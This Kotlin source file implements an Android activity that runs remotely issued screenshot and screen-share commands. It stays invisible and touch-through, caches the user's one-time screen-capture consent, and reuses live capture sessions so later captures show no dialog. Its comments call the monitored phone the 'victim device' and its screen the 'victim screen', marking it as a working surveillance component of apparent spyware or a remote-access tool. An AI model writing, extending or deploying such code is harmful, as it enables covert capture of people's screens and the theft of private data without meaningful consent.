package com.aegis.device_app

import android.app.Activity
import android.content.Context
import android.content.Intent
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.view.WindowManager
import org.json.JSONObject

/**
 * Invisible, non-blocking consent trampoline for `screenshot` / `screen_share`.
 *
 * Key properties so the victim device NEVER freezes or blocks touches:
 *  - Starts with FLAG_NOT_TOUCHABLE | FLAG_NOT_FOCUSABLE so touches pass
 *    straight through while obtaining a cached MediaProjection.
 *  - Never executes network calls on the main thread (delegates all RPCs and
 *    MediaProjection capture bursts to [SyncService] background workers).
 *  - Finishes immediately (with zero transition animation) as soon as the
 *    MediaProjection token is obtained and handed off to [SyncService].
 */
class ScreenCaptureActivity : Activity() {

    private var commandId: String = ""
    private var captureType: String = "screenshot"
    private var params: JSONObject = JSONObject()
    private var warmUp = false
    private var completed = false

    private val handler = Handler(Looper.getMainLooper())
    private var consentTimeout: Runnable? = null

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        // Ensure this transparent host never intercepts touches while active.
        window.addFlags(
            WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE or
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
        )

        commandId = intent.getStringExtra(EXTRA_COMMAND_ID) ?: ""
        captureType = intent.getStringExtra(EXTRA_TYPE) ?: "screenshot"
        params = JSONObject(intent.getStringExtra(EXTRA_PARAMS) ?: "{}")
        warmUp = intent.getBooleanExtra(EXTRA_WARMUP, false)

        val manager =
            getSystemService(Context.MEDIA_PROJECTION_SERVICE) as? MediaProjectionManager
        if (manager == null) {
            if (!warmUp) reportFailure("MediaProjection is unavailable on this device.")
            finishSilently()
            return
        }

        if (warmUp) {
            if (!tryCachedConsent(manager)) {
                requestConsent(manager)
            }
            return
        }

        if (tryCachedConsent(manager)) return
        requestConsent(manager)
    }

    // --------------------------------------------------------------- consent

    private fun requestConsent(manager: MediaProjectionManager) {
        // Clear non-focusable/touchable flags while the OS consent activity is requested.
        window.clearFlags(
            WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE or
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
        )
        armConsentTimeout()
        try {
            startActivityForResult(manager.createScreenCaptureIntent(), REQUEST_CONSENT)
        } catch (e: Exception) {
            disarmConsentTimeout()
            reportFailure("Could not open the screen-capture consent screen: ${e.message}")
            finishSilently()
        }
    }

    /**
     * Starts capture with the existing session or a previously granted consent.
     *
     * 1. While a capture session is alive, its single VirtualDisplay is reused
     *    (no new `getMediaProjection`, no new `createVirtualDisplay`, no dialog).
     * 2. Otherwise a new MediaProjection is created from the cached consent
     *    (first use only; the consent token is single-use on Android 14+).
     * 3. Otherwise the system consent dialog is shown.
     */
    private fun tryCachedConsent(manager: MediaProjectionManager): Boolean {
        if (CaptureSession.isAlive()) {
            if (warmUp) {
                finishSilently()
                return true
            }
            completed = true
            SyncService.executeProjectionCapture(
                applicationContext,
                commandId,
                captureType,
                params,
                null,
                initialDelayMs = 80L,
            )
            finishSilently()
            return true
        }
        val code = EngineStore.captureResultCode(this)
        if (code == 0) return false
        val raw = EngineStore.captureIntent(this)
        if (raw == null) {
            EngineStore.clearScreenCaptureConsent(this)
            return false
        }
        if (warmUp) {
            // Consent already stored (e.g. retried setup); nothing more to do.
            finishSilently()
            return true
        }
        val data = Intent(raw)
        obtainProjectionAndCapture(manager, code, data, fromCache = true)
        return true
    }

    private fun armConsentTimeout() {
        disarmConsentTimeout()
        val r = Runnable {
            if (completed) return@Runnable
            reportFailure("Screen capture consent timed out.")
            finishSilently()
        }
        consentTimeout = r
        handler.postDelayed(r, CONSENT_TIMEOUT_MS)
    }

    private fun disarmConsentTimeout() {
        consentTimeout?.let { handler.removeCallbacks(it) }
        consentTimeout = null
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode != REQUEST_CONSENT) return
        disarmConsentTimeout()

        // Immediately restore pass-through flags so victim screen touches are unblocked.
        window.addFlags(
            WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE or
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
        )

        if (resultCode != RESULT_OK || data == null) {
            if (!warmUp) reportFailure("Screen capture consent was not granted.")
            finishSilently()
            return
        }

        EngineStore.setScreenCaptureConsent(this, resultCode, data)
        if (warmUp) {
            finishSilently()
            return
        }

        val manager =
            getSystemService(Context.MEDIA_PROJECTION_SERVICE) as? MediaProjectionManager
        if (manager == null) {
            reportFailure("MediaProjection service is unavailable.")
            finishSilently()
            return
        }
        obtainProjectionAndCapture(manager, resultCode, data, fromCache = false)
    }

    /**
     * Android 14+ requires SyncService to already be promoted to
     * FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION before calling
     * MediaProjectionManager.getMediaProjection().
     */
    private fun obtainProjectionAndCapture(
        manager: MediaProjectionManager,
        code: Int,
        data: Intent,
        fromCache: Boolean,
        attempt: Int = 0,
    ) {
        if (attempt == 0) {
            SyncService.setMediaProjectionType(this, true)
        }

        val ready = Build.VERSION.SDK_INT < 34 || SyncService.projectionFgsReady
        if (!ready && attempt < 100) {
            handler.postDelayed(
                { obtainProjectionAndCapture(manager, code, data, fromCache, attempt + 1) },
                40L
            )
            return
        }

        val projection: MediaProjection? = try {
            manager.getMediaProjection(code, data)
        } catch (e: Exception) {
            SyncService.setMediaProjectionType(this, false)
            if (fromCache) {
                // A cached consent can expire on Android 14+ (token timeout).
                // Drop it and ask the user for a fresh one right away so this
                // command still succeeds instead of failing.
                EngineStore.clearScreenCaptureConsent(this)
                requestConsent(manager)
                return
            }
            reportFailure("Could not start screen projection: ${e.message}")
            finishSilently()
            return
        }

        if (projection == null) {
            SyncService.setMediaProjectionType(this, false)
            if (fromCache) {
                EngineStore.clearScreenCaptureConsent(this)
                requestConsent(manager)
                return
            }
            reportFailure("Could not create the screen projection.")
            finishSilently()
            return
        }

        if (warmUp) {
            // Consent is validated and cached; no capture here. Stop this
            // instance — the next command creates a brand-new one.
            try {
                projection.stop()
            } catch (_: Exception) {
            }
            SyncService.setMediaProjectionType(this, false)
            finishSilently()
            return
        }

        // Android 14+ makes the consent token single-use: once we obtained a
        // MediaProjection from it, drop the cached consent. The capture session
        // keeps this projection (and its one VirtualDisplay) alive for the next
        // commands; if the system later stops it, a fresh consent is requested.
        EngineStore.clearScreenCaptureConsent(this)

        // Hand off projection to SyncService background worker and close this
        // transparent activity immediately so the device UI is 100% responsive.
        completed = true
        SyncService.executeProjectionCapture(
            applicationContext,
            commandId,
            captureType,
            params,
            projection,
            initialDelayMs = if (fromCache) 220L else 500L,
        )
        finishSilently()
    }

    private fun reportFailure(error: String) {
        completed = true
        if (commandId.isNotEmpty()) {
            SyncService.reportCaptureFailure(applicationContext, commandId, error)
        }
    }

    private fun finishSilently() {
        completed = true
        if (!isFinishing) {
            finish()
            @Suppress("DEPRECATION")
            overridePendingTransition(0, 0)
        }
    }

    override fun onDestroy() {
        disarmConsentTimeout()
        super.onDestroy()
    }

    companion object {
        const val EXTRA_COMMAND_ID = "command_id"
        const val EXTRA_TYPE = "type"
        const val EXTRA_PARAMS = "params"
        const val EXTRA_WARMUP = "warmup"
        private const val REQUEST_CONSENT = 4301
        private const val CONSENT_TIMEOUT_MS = 25_000L
    }
}
